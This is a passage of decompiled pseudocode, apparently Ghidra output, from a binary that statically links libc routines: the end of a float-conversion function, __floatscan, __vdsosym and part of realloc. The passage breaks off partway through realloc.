            if (uVar2 == uVar17) goto LAB_001121b0;
            uVar3 = uVar2 - 1 & 0x7ff;
          }
          if (uVar2 == uVar17) break;
          if (uVar22 == 0) {
            uVar19 = uVar3 - 1;
            uVar3 = uVar2 - 1 & 0x7ff;
            uVar21 = uVar2;
          }
          else {
            uVar3 = uVar2 - 1 & 0x7ff;
          }
        }
LAB_001121b0:
        if ((uint)uVar15 != 0) {
          uVar5 = (ulong)(iVar10 + 9);
          uVar17 = uVar17 - 1 & 0x7ff;
          if (uVar21 == uVar17) {
            uVar21 = uVar3 - 1 & 0x7ff;
            local_2048[uVar21] = local_2048[uVar21] | local_2048[(int)uVar3];
            uVar21 = uVar3;
          }
          local_2048[(int)uVar17] = (uint)uVar15;
          goto LAB_001120e0;
        }
      } while (iVar10 < 0x1b);
    }
  }
LAB_00112210:
  uVar19 = uVar21;
  lVar8 = 0;
  do {
    uVar21 = uVar17 + (int)lVar8 & 0x7ff;
    if (uVar19 == uVar21) break;
    if (local_2048[uVar21] < (uint)(&th_0)[lVar8]) break;
    if ((uint)(&th_0)[lVar8] < local_2048[uVar21]) goto LAB_00112247;
    lVar8 = lVar8 + 1;
  } while (lVar8 != 3);
  if ((int)uVar5 != 0x1b) {
LAB_00112247:
    iVar10 = (uint)(0x24 < (int)uVar5) * 8 + 1;
    iVar18 = iVar18 + iVar10;
    uVar21 = uVar19;
    if (uVar17 != uVar19) {
      sVar9 = (sbyte)iVar10;
      uVar3 = 0;
      uVar21 = uVar17;
      do {
        while( true ) {
          uVar2 = (local_2048[(int)uVar21] & (1 << sVar9) - 1U) * (1000000000 >> sVar9);
          uVar16 = (local_2048[(int)uVar21] >> sVar9) + uVar3;
          local_2048[(int)uVar21] = uVar16;
          uVar3 = uVar2;
          if ((uVar17 != uVar21) || (uVar16 != 0)) break;
          uVar5 = (ulong)((int)uVar5 - 9);
          uVar21 = uVar21 + 1 & 0x7ff;
          uVar17 = uVar17 + 1 & 0x7ff;
          if (uVar19 == uVar21) goto LAB_001122d0;
        }
        uVar21 = uVar21 + 1 & 0x7ff;
      } while (uVar19 != uVar21);
LAB_001122d0:
      if (uVar2 != 0) {
        uVar3 = uVar19 + 1 & 0x7ff;
        if (uVar3 == uVar17) {
          local_2048[uVar21 - 1 & 0x7ff] = local_2048[uVar21 - 1 & 0x7ff] | 1;
        }
        else {
          local_2048[(int)uVar19] = uVar2;
          uVar21 = uVar3;
        }
      }
    }
    goto LAB_00112210;
  }
  uVar21 = uVar17;
  do {
    if ((uVar21 & 0x7ff) == uVar19) {
      uVar19 = uVar19 + 1 & 0x7ff;
      local_2048[(int)(uVar19 - 1)] = 0;
    }
    uVar21 = uVar21 + 1;
  } while (uVar21 != uVar17 + 3);
  uVar21 = iVar18 + 0x40;
  iVar10 = uVar21 - param_4;
  if (iVar10 < param_3) {
    if (-1 < iVar10) {
      bVar1 = true;
      local_2058 = iVar10;
      goto LAB_001123fa;
    }
    iVar20 = 0x40;
    local_2058 = 0;
    __n = 0x7f;
    bVar1 = true;
LAB_00112415:
    scalbn(DAT_001154b0,__n);
    copysignl();
    scalbn(DAT_001154b0,iVar20);
    fmodl();
    lVar23 = in_ST1;
    in_ST0 = in_ST2;
    in_ST1 = in_ST3;
  }
  else {
    bVar1 = false;
    local_2058 = param_3;
LAB_001123fa:
    if (local_2058 < 0x40) {
      __n = 0x7f - local_2058;
      iVar20 = 0x40 - local_2058;
      goto LAB_00112415;
    }
    lVar23 = (longdouble)0;
  }
  uVar3 = uVar17 + 3 & 0x7ff;
  lVar24 = in_ST0;
  if (uVar3 != uVar19) {
    uVar3 = local_2048[uVar3];
    if (uVar3 < 500000000) {
      if ((uVar3 != 0) || ((uVar17 + 4 & 0x7ff) != uVar19)) {
        lVar23 = lVar23 + (longdouble)((double)param_5 * _DAT_001154d0);
      }
    }
    else if ((uVar3 == 500000000) && ((uVar17 + 4 & 0x7ff) == uVar19)) {
      lVar23 = lVar23 + (longdouble)((double)param_5 * _DAT_001154d8);
    }
    else {
      lVar23 = lVar23 + (longdouble)((double)param_5 * _DAT_001154e0);
    }
    if ((local_2058 < 0x3f) && (fmodl(), lVar24 = in_ST1, in_ST0 == (longdouble)0)) {
      lVar23 = (longdouble)1 + lVar23;
    }
  }
  if ((-param_3 - param_4) + -1 <= (int)(uVar21 & 0x7fffffff)) {
    iVar20 = (-param_3 - param_4) + 3;
    fabsl();
    if ((longdouble)_DAT_00115474 <= lVar24) {
      iVar18 = iVar18 + 1;
      if ((bVar1) && (iVar10 != local_2058)) {
        bVar1 = true;
        goto LAB_00112665;
      }
      if ((int)uVar21 < iVar20) goto LAB_00112597;
    }
    else {
      uVar21 = iVar18 + 0x3f;
LAB_00112665:
      if (((int)uVar21 < iVar20) && (((longdouble)0 == lVar23 || (!bVar1)))) goto LAB_00112597;
    }
    piVar6 = __errno_location();
    *piVar6 = 0x22;
  }
LAB_00112597:
  scalbnl(iVar18);
LAB_00111db6:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


// ---------------------------------------------------------
// Function: __floatscan @ 00112800
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

int * __floatscan(long param_1,uint param_2,int param_3)

{
  char *pcVar1;
  int iVar2;
  byte *pbVar3;
  bool bVar4;
  bool bVar5;
  uint uVar6;
  int iVar7;
  int *in_RAX;
  int *piVar8;
  int *piVar9;
  uint uVar10;
  ulong uVar11;
  long lVar12;
  long lVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  ulong uVar17;
  bool bVar18;
  longdouble in_ST0;
  longdouble lVar19;
  longdouble lVar20;
  int *local_b8;
  
  if (2 < param_2) {
    return in_RAX;
  }
  iVar7 = *(int *)(CSWTCH_16 + (ulong)param_2 * 4);
  iVar2 = *(int *)(CSWTCH_17 + (ulong)param_2 * 4);
  do {
    pbVar3 = *(byte **)(param_1 + 8);
    if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
      uVar10 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar3 + 1;
      uVar10 = (uint)*pbVar3;
    }
  } while ((uVar10 - 9 < 5) || (uVar10 == 0x20));
  iVar15 = 1;
  if ((uVar10 - 0x2b & 0xfffffffd) == 0) {
    iVar15 = (uint)(uVar10 == 0x2d) * -2 + 1;
    pbVar3 = *(byte **)(param_1 + 8);
    if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
      uVar10 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar3 + 1;
      uVar10 = (uint)*pbVar3;
    }
  }
  piVar8 = (int *)0x69;
  uVar11 = 0;
  uVar17 = uVar11;
  if ((uVar10 | 0x20) == 0x69) {
    do {
      if (uVar17 == 7) {
        return piVar8;
      }
      pbVar3 = *(byte **)(param_1 + 8);
      if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
        uVar10 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 8) = pbVar3 + 1;
        uVar10 = (uint)*pbVar3;
      }
      uVar11 = uVar17 + 1;
      lVar13 = uVar17 + 1;
      piVar8 = (int *)(ulong)(uint)(int)"infinity"[lVar13];
      uVar17 = uVar11;
    } while ((uVar10 | 0x20) == (int)"infinity"[lVar13]);
  }
  if (uVar11 == 3) {
    if (-1 < *(long *)(param_1 + 0xc0)) {
      *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
    }
  }
  else {
    if ((uVar11 < 4) || (param_3 == 0)) {
      if (uVar11 == 0) {
        lVar13 = 0;
        lVar12 = 0;
        if ((uVar10 | 0x20) == 0x6e) {
          do {
            pbVar3 = *(byte **)(param_1 + 8);
            if (lVar12 == 2) {
              if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                iVar7 = __shgetc(param_1);
                bVar18 = iVar7 != 0x28;
              }
              else {
                *(byte **)(param_1 + 8) = pbVar3 + 1;
                bVar18 = *pbVar3 != 0x28;
              }
              piVar8 = (int *)0x1;
              if (bVar18 != false) {
                if (*(long *)(param_1 + 0xc0) < 0) {
                  return (int *)(ulong)bVar18;
                }
                *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
                return (int *)(ulong)bVar18;
              }
              goto LAB_00112ad8;
            }
            if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
              uVar10 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 8) = pbVar3 + 1;
              uVar10 = (uint)*pbVar3;
            }
            lVar13 = lVar12 + 1;
            pcVar1 = &UNK_00115170 + lVar12;
            lVar12 = lVar13;
          } while ((uVar10 | 0x20) == (int)*pcVar1);
        }
        if (lVar13 == 0) {
          if (uVar10 == 0x30) {
            pbVar3 = *(byte **)(param_1 + 8);
            if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
              uVar14 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 8) = pbVar3 + 1;
              uVar14 = (uint)*pbVar3;
            }
            if ((uVar14 | 0x20) == 0x78) {
              pbVar3 = *(byte **)(param_1 + 8);
              if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                piVar8 = (int *)__shgetc(param_1);
              }
              else {
                *(byte **)(param_1 + 8) = pbVar3 + 1;
                piVar8 = (int *)(ulong)*pbVar3;
              }
              bVar18 = false;
              if ((int)piVar8 == 0x30) {
                do {
                  pbVar3 = *(byte **)(param_1 + 8);
                  if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                    piVar8 = (int *)__shgetc(param_1);
                  }
                  else {
                    *(byte **)(param_1 + 8) = pbVar3 + 1;
                    piVar8 = (int *)(ulong)*pbVar3;
                  }
                } while ((int)piVar8 == 0x30);
                bVar18 = true;
              }
              uVar17 = 0;
              bVar5 = false;
              if ((int)piVar8 == 0x2e) {
                pbVar3 = *(byte **)(param_1 + 8);
                if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                  piVar8 = (int *)__shgetc(param_1);
                }
                else {
                  *(byte **)(param_1 + 8) = pbVar3 + 1;
                  piVar8 = (int *)(ulong)*pbVar3;
                }
                uVar17 = 0;
                bVar5 = true;
                if ((int)piVar8 == 0x30) {
                  do {
                    pbVar3 = *(byte **)(param_1 + 8);
                    if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                      piVar8 = (int *)__shgetc(param_1);
                    }
                    else {
                      *(byte **)(param_1 + 8) = pbVar3 + 1;
                      piVar8 = (int *)(ulong)*pbVar3;
                    }
                    uVar17 = uVar17 - 1;
                  } while ((int)piVar8 == 0x30);
                  bVar18 = true;
                  bVar5 = true;
                }
              }
              lVar19 = (longdouble)1;
              uVar11 = 0;
              bVar4 = false;
              uVar10 = 0;
              lVar20 = (longdouble)0;
LAB_00112cce:
              uVar14 = (int)piVar8 - 0x30;
              if (uVar14 < 10) goto LAB_00112d22;
              do {
                uVar6 = (uint)piVar8;
                uVar16 = uVar6 | 0x20;
                if (5 < uVar16 - 0x61) {
                  if (uVar6 == 0x2e) goto LAB_00112cf0;
                  if (!bVar18) {
                    if (*(long *)(param_1 + 0xc0) < 0) {
LAB_00112e8c:
                      if (param_3 != 0) {
                        return piVar8;
                      }
                      goto LAB_00112e91;
                    }
                    lVar13 = *(long *)(param_1 + 8);
                    if (param_3 != 0) {
                      if (!bVar5) {
                        *(int **)(param_1 + 8) = (int *)(lVar13 + -2);
                        return (int *)(lVar13 + -2);
                      }
                      goto LAB_00112fa0;
                    }
                    goto LAB_00113193;
                  }
                  if (!bVar5) {
                    uVar17 = uVar11;
                  }
                  if ((long)uVar11 < 8) {
LAB_00112df3:
                    if ((uVar11 & 1) == 0) goto LAB_00112e05;
                    uVar10 = uVar10 << 4;
                    for (uVar11 = uVar11 + 1; uVar11 != 8; uVar11 = uVar11 + 2) {
LAB_00112e05:
                      uVar10 = uVar10 << 8;
                    }
                  }
                  if (uVar16 == 0x70) {
                    piVar8 = (int *)scanexp(param_1,param_3);
                    if (piVar8 == (int *)0x8000000000000000) {
                      if (param_3 == 0) goto LAB_00112a9a;
                      goto LAB_00112e1c;
                    }
                  }
                  else {
LAB_00112e1c:
                    if (-1 < *(long *)(param_1 + 0xc0)) {
                      *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
                    }
                    piVar8 = (int *)0x0;
                  }
                  if (uVar10 == 0) {
                    return piVar8;
                  }
                  piVar8 = piVar8 + (uVar17 - 8);
                  if ((long)-iVar2 < (long)piVar8) {
                    piVar8 = __errno_location();
                    *piVar8 = 0x22;
                    return piVar8;
                  }
                  if ((long)piVar8 < (long)(iVar2 + -0x80)) {
                    piVar8 = __errno_location();
                    *piVar8 = 0x22;
                    return piVar8;
                  }
                  if (-1 < (int)uVar10) {
                    do {
                      uVar10 = uVar10 * 2;
                      lVar19 = lVar20;
                      if ((longdouble)_DAT_00115478 <= lVar20) {
                        uVar10 = uVar10 + 1;
                        lVar19 = lVar20 - (longdouble)1;
                      }
                      lVar20 = lVar19 + lVar20;
                      piVar8 = (int *)((long)piVar8 - 1);
                    } while (-1 < (int)uVar10);
                  }
                  if (((long)piVar8 + (0x20 - (long)iVar2) < (long)iVar7) &&
                     (iVar7 = ((int)piVar8 - iVar2) + 0x20, iVar7 < 0)) {
                    iVar7 = 0;
                  }
                  else if (0x3f < iVar7) {
                    in_ST0 = (longdouble)0;
                    goto LAB_0011306b;
                  }
                  scalbn(DAT_001154b0,0x5f - iVar7);
                  copysignl();
                  if (((iVar7 < 0x20) && ((longdouble)0 != lVar20)) && ((uVar10 & 1) == 0)) {
                    uVar10 = uVar10 + 1;
                    lVar20 = (longdouble)0;
                  }
LAB_0011306b:
                  in_ST0 = ((longdouble)uVar10 * (longdouble)iVar15 + in_ST0 +
                           lVar20 * (longdouble)iVar15) - in_ST0;
                  if (in_ST0 == (longdouble)0) {
                    piVar9 = __errno_location();
                    *piVar9 = 0x22;
                  }
                  local_b8 = SUB108(in_ST0,0);
                  scalbnl((ulong)piVar8 & 0xffffffff);
                  return local_b8;
                }
                if (uVar6 != 0x2e) {
                  if ((int)uVar6 < 0x3a) goto LAB_00112d22;
                  uVar14 = uVar16 - 0x57;
                  goto LAB_00112d22;
                }
LAB_00112cf0:
                if (bVar5) {
                  if (!bVar18) {
                    if (*(long *)(param_1 + 0xc0) < 0) goto LAB_00112e8c;
                    lVar13 = *(long *)(param_1 + 8);
                    if (param_3 != 0) {
LAB_00112fa0:
                      *(int **)(param_1 + 8) = (int *)(lVar13 + -3);
                      return (int *)(lVar13 + -3);
                    }
LAB_00113193:
                    *(long *)(param_1 + 8) = lVar13 + -1;
LAB_00112e91:
                    piVar8 = (int *)__shlim(param_1,0);
                    return piVar8;
                  }
                  uVar16 = 0x2e;
                  if ((long)uVar11 < 8) goto LAB_00112df3;
                  goto LAB_00112e1c;
                }
                bVar5 = true;
                uVar17 = uVar11;
                while( true ) {
                  pbVar3 = *(byte **)(param_1 + 8);
                  if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
                    piVar8 = (int *)__shgetc(param_1);
                    goto LAB_00112cce;
                  }
                  *(byte **)(param_1 + 8) = pbVar3 + 1;
                  piVar8 = (int *)(ulong)*pbVar3;
                  uVar14 = *pbVar3 - 0x30;
                  if (9 < uVar14) break;
LAB_00112d22:
                  if ((long)uVar11 < 8) {
                    uVar10 = uVar10 * 0x10 + uVar14;
                  }
                  else if ((long)uVar11 < 0x11) {
                    lVar19 = lVar19 * (longdouble)_DAT_00115498;
                    lVar20 = (longdouble)(int)uVar14 * lVar19 + lVar20;
                  }
                  else if ((uVar14 != 0) && (!bVar4)) {
                    bVar4 = true;
                    lVar20 = (longdouble)_DAT_00115478 * lVar19 + lVar20;
                  }
                  uVar11 = uVar11 + 1;
                  bVar18 = true;
                }
              } while( true );
            }
            if (-1 < *(long *)(param_1 + 0xc0)) {
              *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
            }
          }
          piVar8 = (int *)decfloat(param_1,uVar10,iVar7,iVar2,iVar15,param_3);
          return piVar8;
        }
      }
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      goto LAB_00112a8f;
    }
    piVar8 = *(int **)(param_1 + 0xc0);
    if ((long)piVar8 < 0) goto LAB_00112900;
    *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
    do {
      if (-1 < (long)piVar8) {
        do {
          uVar11 = uVar11 - 1;
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
        } while (uVar11 != 3);
        return piVar8;
      }
LAB_00112900:
      uVar11 = uVar11 - 1;
    } while (uVar11 != 3);
  }
  return piVar8;
LAB_00112ad8:
  pbVar3 = *(byte **)(param_1 + 8);
  if (pbVar3 == *(byte **)(param_1 + 0xb8)) {
    piVar9 = (int *)__shgetc(param_1);
  }
  else {
    *(byte **)(param_1 + 8) = pbVar3 + 1;
    piVar9 = (int *)(ulong)*pbVar3;
  }
  iVar7 = (int)piVar9;
  if (iVar7 < 0x3a) {
    if (iVar7 < 0x30) {
      if (iVar7 == 0x29) {
        return piVar9;
      }
LAB_00112b42:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      if (param_3 != 0) {
        do {
          piVar9 = piVar8;
          piVar8 = (int *)((long)piVar9 - 1);
          if (piVar9 == (int *)0x0) {
            return piVar8;
          }
        } while (*(long *)(param_1 + 0xc0) < 0);
        if (((ulong)piVar8 & 1) == 0) {
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
          bVar18 = piVar8 == (int *)0x0;
          piVar8 = (int *)((long)piVar9 - 2);
          if (bVar18) {
            return piVar8;
          }
        }
        do {
          piVar8 = (int *)((long)piVar8 - 2);
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
          *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
        } while (piVar8 != (int *)0xffffffffffffffff);
        return (int *)0xffffffffffffffff;
      }
LAB_00112a8f:
      piVar8 = __errno_location();
      *piVar8 = 0x16;
LAB_00112a9a:
      piVar8 = (int *)__shlim(param_1,0);
      return piVar8;
    }
  }
  else if ((0x39 < iVar7 - 0x41U) ||
          ((0x3ffffff43ffffffU >> ((ulong)(iVar7 - 0x41U) & 0x3f) & 1) == 0)) goto LAB_00112b42;
  piVar8 = (int *)((long)piVar8 + 1);
  goto LAB_00112ad8;
}


// ---------------------------------------------------------
// Function: __vdsosym @ 001131c0
// ---------------------------------------------------------

long __vdsosym(char *param_1,char *param_2)

{
  ushort uVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  ulong uVar6;
  uint *puVar7;
  int *piVar8;
  uint *puVar9;
  uint *puVar10;
  uint *puVar11;
  uint *puVar12;
  uint *puVar13;
  uint *puVar14;
  uint *puVar15;
  undefined8 *puVar16;
  long *plVar17;
  uint *puVar18;
  uint *puVar19;
  uint *puVar20;
  uint *puVar21;
  
  lVar4 = *DAT_00118508;
  if (lVar4 == 0x21) {
    lVar4 = 8;
  }
  else {
    lVar3 = 0;
    do {
      lVar5 = lVar3;
      if (lVar4 == 0) {
        return 0;
      }
      lVar3 = lVar5 + 2;
      lVar4 = DAT_00118508[lVar3];
    } while (lVar4 != 0x21);
    lVar4 = lVar5 * 8 + 0x18;
  }
  lVar4 = *(long *)((long)DAT_00118508 + lVar4);
  if ((lVar4 != 0) && (uVar1 = *(ushort *)(lVar4 + 0x38), uVar1 != 0)) {
    puVar16 = (undefined8 *)0x0;
    uVar6 = 0;
    lVar3 = -1;
    piVar8 = (int *)(*(long *)(lVar4 + 0x20) + lVar4);
    do {
      while (*piVar8 == 1) {
        uVar6 = uVar6 + 1;
        lVar3 = (*(long *)(piVar8 + 2) + lVar4) - *(long *)(piVar8 + 4);
        piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar4 + 0x36));
        if (uVar6 == uVar1) goto LAB_0011329e;
      }
      if (*piVar8 == 2) {
        puVar16 = (undefined8 *)(*(long *)(piVar8 + 2) + lVar4);
      }
      uVar6 = uVar6 + 1;
      piVar8 = (int *)((long)piVar8 + (ulong)*(ushort *)(lVar4 + 0x36));
    } while (uVar6 != uVar1);
LAB_0011329e:
    if (((puVar16 != (undefined8 *)0x0) && (lVar3 != -1)) &&
       (puVar9 = (uint *)*puVar16, puVar9 != (uint *)0x0)) {
      plVar17 = puVar16 + 1;
      puVar13 = (uint *)0x0;
      puVar18 = (uint *)0x0;
      puVar14 = (uint *)0x0;
      puVar12 = (uint *)0x0;
      puVar10 = (uint *)0x0;
      puVar20 = (uint *)0x0;
LAB_001132f9:
      do {
        puVar21 = (uint *)(*plVar17 + lVar3);
        puVar7 = puVar14;
        puVar11 = puVar12;
        puVar15 = puVar10;
        puVar19 = puVar21;
        if (puVar9 != (uint *)0x6ffffef5) {
          puVar19 = puVar20;
          if (puVar9 < (uint *)0x6ffffef6) {
            puVar11 = puVar21;
            if (((puVar9 != (uint *)0x5) &&
                (puVar7 = puVar21, puVar11 = puVar12, puVar9 != (uint *)0x6)) &&
               (puVar7 = puVar14, puVar9 == (uint *)0x4)) {
              puVar18 = puVar21;
            }
          }
          else {
            puVar15 = puVar21;
            if (puVar9 != (uint *)0x6ffffff0) {
              if (puVar9 == (uint *)0x6ffffffc) {
                puVar13 = puVar21;
              }
              puVar9 = (uint *)plVar17[1];
              plVar17 = plVar17 + 2;
              puVar15 = puVar10;
              if (puVar9 == (uint *)0x0) break;
              goto LAB_001132f9;
            }
          }
        }
        puVar9 = (uint *)plVar17[1];
        plVar17 = plVar17 + 2;
        puVar14 = puVar7;
        puVar12 = puVar11;
        puVar10 = puVar15;
        puVar20 = puVar19;
      } while (puVar9 != (uint *)0x0);
      if ((puVar11 != (uint *)0x0) && (puVar7 != (uint *)0x0)) {
        if (puVar13 == (uint *)0x0) {
          puVar15 = puVar9;
        }
        if (puVar18 == (uint *)0x0) {
          if (puVar19 == (uint *)0x0) {
            return 0;
          }
          uVar6 = (ulong)*puVar19;
          if (uVar6 == 0) {
            return 0;
          }
          puVar14 = puVar19 + (ulong)puVar19[2] * 2 + 4;
          puVar18 = (uint *)0x0;
          puVar12 = puVar14;
          do {
            puVar20 = puVar18;
            puVar10 = (uint *)(ulong)*puVar12;
            puVar18 = puVar20;
            if (puVar20 < puVar10) {
              puVar18 = puVar10;
            }
            puVar12 = puVar12 + 1;
          } while (puVar14 + uVar6 != puVar12);
          if (puVar20 == (uint *)0x0 && puVar10 == (uint *)0x0) {
            return 0;
          }
          do {
            puVar18 = (uint *)((long)puVar18 + 1);
          } while ((puVar14[(long)puVar18 + (uVar6 - puVar19[1]) + -1] & 1) == 0);
        }
        else {
          puVar18 = (uint *)(ulong)puVar18[1];
        }
        if (puVar18 != (uint *)0x0) {
          do {
            if (((((0x27U >> ((byte)puVar7[1] & 0xf) & 1) != 0) &&
                 ((0x406U >> ((byte)puVar7[1] >> 4) & 1) != 0)) &&
                (*(short *)((long)puVar7 + 6) != 0)) &&
               (iVar2 = strcmp(param_2,(char *)((ulong)*puVar7 + (long)puVar11)), iVar2 == 0)) {
              if (puVar15 == (uint *)0x0) {
LAB_0011349b:
                return lVar3 + *(long *)(puVar7 + 2);
              }
              puVar14 = puVar13;
              while (((*puVar14 & 0x10000) != 0 ||
                     ((((ushort)puVar14[1] ^ *(ushort *)((long)puVar15 + (long)puVar9 * 2)) & 0x7fff
                      ) != 0))) {
                if (puVar14[4] == 0) goto LAB_00113410;
                puVar14 = (uint *)((long)puVar14 + (ulong)puVar14[4]);
              }
              iVar2 = strcmp(param_1,(char *)((ulong)*(uint *)((long)puVar14 + (ulong)puVar14[3]) +
                                             (long)puVar11));
              if (iVar2 == 0) goto LAB_0011349b;
            }
LAB_00113410:
            puVar9 = (uint *)((long)puVar9 + 1);
            puVar7 = puVar7 + 6;
          } while (puVar18 != puVar9);
        }
      }
    }
  }
  return 0;
}


// ---------------------------------------------------------
// Function: realloc @ 00113570
// ---------------------------------------------------------

void * realloc(void *param_1,ulong param_2)

{
  int iVar1;
  char *pcVar2;
  void *pvVar3;
  undefined1 *puVar4;
  int iVar5;
  ulong uVar6;
  ulong uVar7;
  int *piVar8;
  long lVar9;
  void *pvVar10;
  long lVar11;
  byte bVar12;
  int iVar13;
  byte bVar14;
  ulong uVar15;
  char cVar16;
  uint uVar17;
  ulong uVar18;
  uint uVar19;
  
  if (param_1 == (void *)0x0) {
    pvVar10 = (void *)__libc_malloc_impl(param_2);
    return pvVar10;
  }
  if (0x7fffffffffffeffe < param_2) {
    piVar8 = __errno_location();
    *piVar8 = 0xc;
    return (void *)0x0;
  }
  if (((ulong)param_1 & 0xf) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar15 = (ulong)*(ushort *)((long)param_1 + -2);
  uVar17 = *(byte *)((long)param_1 + -3) & 0x1f;
  uVar19 = *(byte *)((long)param_1 + -3) & 0x1f;
  if (*(char *)((long)param_1 + -4) != '\0') {
    if (*(ushort *)((long)param_1 + -2) != 0) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar15 = (ulong)*(int *)((long)param_1 + -8);
    if (*(int *)((long)param_1 + -8) < 0x10000) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  iVar13 = (int)uVar15;
  uVar7 = *(ulong *)((long)param_1 + (-0x10 - (long)(iVar13 << 4)));
  if ((long)param_1 + (-0x10 - (long)(iVar13 << 4)) != *(long *)(uVar7 + 0x10)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(byte *)(uVar7 + 0x20) & 0x1f) < uVar19) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar7 + 0x18) >> uVar17 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar7 + 0x1c) >> uVar17 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (*(long *)(uVar7 & 0xfffffffffffff000) != __malloc_context) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar17 = *(ushort *)(uVar7 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar17 < 0x30) {
    if (iVar13 < (int)(uVar19 * *(ushort *)(__malloc_size_classes + (ulong)uVar17 * 2))) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if ((int)((uVar19 + 1) * (uint)*(ushort *)(__malloc_size_classes + (ulong)uVar17 * 2)) <= iVar13
       ) {
LAB_00113b99:
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (*(ulong *)(uVar7 + 0x20) < 0x1000) goto LAB_00113c10;
LAB_00113ba4:
    uVar6 = *(ulong *)(uVar7 + 0x20) & 0xfffffffffffff000;
    if ((uVar6 >> 4) - 1 < uVar15) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    bVar12 = *(byte *)((long)param_1 + -3);
    bVar14 = bVar12 & 0x1f;
    if ((*(byte *)(uVar7 + 0x20) & 0x1f) == 0) {
      lVar11 = uVar6 - 0x10;
      goto LAB_00113c35;
    }
  }
  else {
    if ((~*(ushort *)(uVar7 + 0x20) & 0xfc0) != 0) goto LAB_00113b99;
    if (0xfff < *(ulong *)(uVar7 + 0x20)) goto LAB_00113ba4;
LAB_00113c10:
    bVar12 = *(byte *)((long)param_1 + -3);
    bVar14 = bVar12 & 0x1f;
  }
  lVar11 = (long)(int)((uint)*(ushort *)
                              (__malloc_size_classes +
                              (ulong)(*(ushort *)(uVar7 + 0x20) >> 6 & 0x3f) * 2) << 4);
LAB_00113c35:
  lVar9 = *(long *)(uVar7 + 0x10) + 0x10 + (ulong)bVar14 * lVar11;
  pcVar2 = (char *)(lVar9 + -4 + lVar11);
  if (bVar12 < 0xa0) {
    uVar15 = (ulong)(bVar12 >> 5);
  }
  else {
    if (bVar12 >> 5 != 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar15 = (ulong)*(uint *)(pcVar2 + -4);
    if (uVar15 < 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (pcVar2[-5] != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  uVar6 = (long)pcVar2 - (long)param_1;
  if (uVar6 < uVar15) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (pcVar2[-uVar15] == '\0') {
    if (*pcVar2 != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    bVar12 = (byte)(*(ushort *)(uVar7 + 0x20) >> 6) & 0x3f;
    uVar18 = 0x1ffeb;
    if (uVar6 < 0x1ffec) {
      uVar18 = uVar6;
    }
    if (uVar18 < param_2) {
      if ((0x1ffeb < param_2) && (0x2f < bVar12)) {
        if ((~*(ushort *)(uVar7 + 0x20) & 0xfc0) != 0) {
          do {
                    /* WARNING: Do nothing block with infinite loop */
          } while( true );
        }
        pvVar10 = *(void **)(uVar7 + 0x10);
        lVar9 = (long)param_1 - lVar9;
        uVar18 = *(ulong *)(uVar7 + 0x20) & 0xfffffffffffff000;
        uVar6 = lVar9 + 0x1013 + param_2 & 0xfffffffffffff000;
        if (uVar18 != uVar6) {
          pvVar10 = mremap(pvVar10,uVar18,uVar6,1);
        }
        if (pvVar10 != (void *)0xffffffffffffffff) {
          *(void **)(uVar7 + 0x10) = pvVar10;
          pvVar3 = (void *)((long)pvVar10 + lVar9 + 0x10);
          cVar16 = '\0';
